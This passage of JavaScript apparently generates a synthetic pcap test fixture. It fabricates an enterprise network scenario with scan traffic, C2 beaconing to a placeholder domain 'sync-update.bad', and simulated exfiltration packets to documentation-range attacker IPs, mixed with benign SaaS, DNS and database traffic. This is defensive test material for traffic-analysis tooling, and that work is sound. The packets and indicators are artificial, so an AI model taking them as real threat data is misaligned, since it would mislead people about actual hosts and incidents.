          frame: buildIpv4Frame({ srcMac: MAC_B, dstMac: MAC_A, srcIp: tip, dstIp: '10.20.1.99', proto: 6, srcPort: s.port, dstPort: 40000 + (idx % 20000), tcpFlags: 0x12 }),
          origLen: 1400,
        });
      }
    }
  }

  // 2. Primary compromised host also has C2 beaconing + 320 KB asymmetric exfiltration to external attacker C2
  const tlsExfil = buildTlsClientHelloPayload('sync-update.bad', 0x0303);
  for (let b = 0; b < 6; b++) {
    const t = baseMs + 4000 + b * 45000;
    recs.push({ tsMs: t, frame: buildIpv4Frame({ srcMac: MAC_A, dstMac: MAC_GW, srcIp: '10.20.1.99', dstIp: '198.51.100.200', proto: 6, srcPort: 51000 + b, dstPort: 443, tcpFlags: 0x02 }) });
    recs.push({ tsMs: t + 30, frame: buildIpv4Frame({ srcMac: MAC_A, dstMac: MAC_GW, srcIp: '10.20.1.99', dstIp: '198.51.100.200', proto: 6, srcPort: 51000 + b, dstPort: 443, tcpFlags: 0x18, payload: tlsExfil }), origLen: 1650 });
    recs.push({ tsMs: t + 90, frame: buildIpv4Frame({ srcMac: MAC_GW, dstMac: MAC_A, srcIp: '198.51.100.200', dstIp: '10.20.1.99', proto: 6, srcPort: 443, dstPort: 51000 + b, tcpFlags: 0x18 }), origLen: 900 });
  }
  recs.push({ tsMs: baseMs + 110000, frame: buildIpv4Frame({ srcMac: MAC_A, dstMac: MAC_GW, srcIp: '10.20.1.99', dstIp: '203.0.113.250', proto: 6, srcPort: 52200, dstPort: 8443, tcpFlags: 0x02 }) });
  for (let p = 0; p < 16; p++) {
    recs.push({ tsMs: baseMs + 110200 + p * 600, frame: buildIpv4Frame({ srcMac: MAC_A, dstMac: MAC_GW, srcIp: '10.20.1.99', dstIp: '203.0.113.250', proto: 6, srcPort: 52200, dstPort: 8443, tcpFlags: 0x18, payload: enc.encode('EXFIL_CHUNK') }), origLen: 20480 });
  }
  recs.push({ tsMs: baseMs + 122000, frame: buildIpv4Frame({ srcMac: MAC_GW, dstMac: MAC_A, srcIp: '203.0.113.250', dstIp: '10.20.1.99', proto: 6, srcPort: 8443, dstPort: 52200, tcpFlags: 0x18 }), origLen: 3600 });

  // 3. 15 additional active internal workstations talking to 35 diverse public SaaS/CDN IPs + 20 internal services + DNS
  const publicBlocks = ['104.18.22', '140.82.121', '52.94.236', '151.101.65', '34.117.59'];
  for (let s = 1; s <= 15; s++) {
    const srcIp = `10.20.1.${10 + s}`;
    // DNS lookup
    recs.push({ tsMs: baseMs + s * 900, frame: buildIpv4Frame({ srcMac: MAC_B, dstMac: MAC_GW, srcIp, dstIp: '10.20.0.53', proto: 17, srcPort: 53000 + s, dstPort: 53, payload: buildDnsPacket(`svc-${s}.cloud.example`, 1) }), origLen: 120 });
    // Connect to 3 external IPs each (~35 unique public targets total)
    for (let k = 0; k < 3; k++) {
      const pubPrefix = publicBlocks[(s + k) % publicBlocks.length];
      const pubIp = `${pubPrefix}.${10 + ((s * 3 + k) % 12)}`;
      const t = baseMs + 15000 + s * 3200 + k * 500;
      recs.push({ tsMs: t, frame: buildIpv4Frame({ srcMac: MAC_B, dstMac: MAC_GW, srcIp, dstIp: pubIp, proto: 6, srcPort: 45000 + s * 10 + k, dstPort: 443, tcpFlags: 0x18 }), origLen: 3200 + s * 400 });
      recs.push({ tsMs: t + 50, frame: buildIpv4Frame({ srcMac: MAC_GW, dstMac: MAC_B, srcIp: pubIp, dstIp: srcIp, proto: 6, srcPort: 443, dstPort: 45000 + s * 10 + k, tcpFlags: 0x18 }), origLen: 18000 + k * 6000 });
    }
    // Internal app/DB traffic
    const dbIp = `10.20.30.${10 + (s % 12)}`;
    recs.push({ tsMs: baseMs + 25000 + s * 1100, frame: buildIpv4Frame({ srcMac: MAC_B, dstMac: MAC_A, srcIp, dstIp: dbIp, proto: 6, srcPort: 46000 + s, dstPort: 5432, tcpFlags: 0x18 }), origLen: 8500 });
    recs.push({ tsMs: baseMs + 25100 + s * 1100, frame: buildIpv4Frame({ srcMac: MAC_A, dstMac: MAC_B, srcIp: dbIp, dstIp: srcIp, proto: 6, srcPort: 5432, dstPort: 46000 + s, tcpFlags: 0x18 }), origLen: 42000 });
  }

  return { name: 'enterprise_mega_scan_260hosts.pcap', bytes: assembleClassicPcap(recs) };
}
